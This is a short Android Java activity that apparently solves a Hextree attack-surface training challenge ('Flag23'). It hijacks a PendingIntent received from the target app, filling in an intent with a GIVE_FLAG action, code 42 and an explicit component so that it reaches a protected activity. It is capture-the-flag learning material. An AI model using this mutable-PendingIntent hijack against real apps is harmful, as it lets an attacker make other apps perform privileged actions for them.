package com.example.HextreePOC;

import android.app.PendingIntent;
import android.content.ComponentName;
import android.content.Intent;
import android.os.Bundle;
import android.util.Log;

import androidx.activity.EdgeToEdge;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.graphics.Insets;
import androidx.core.view.ViewCompat;
import androidx.core.view.WindowInsetsCompat;

public class Flag23 extends AppCompatActivity {

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        EdgeToEdge.enable(this);
        setContentView(R.layout.activity_flag23);
        PendingIntent pendingIntent = (PendingIntent) getIntent().getParcelableExtra("pending_intent");
        Intent solver = new Intent();
        solver.setAction("io.hextree.attacksurface.GIVE_FLAG");
        solver.putExtra("code", 42);
        solver.setComponent(new ComponentName("io.hextree.attacksurface", "io.hextree.attacksurface.activities.Flag23Activity"));
        try {
            pendingIntent.send(this, 0, solver);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}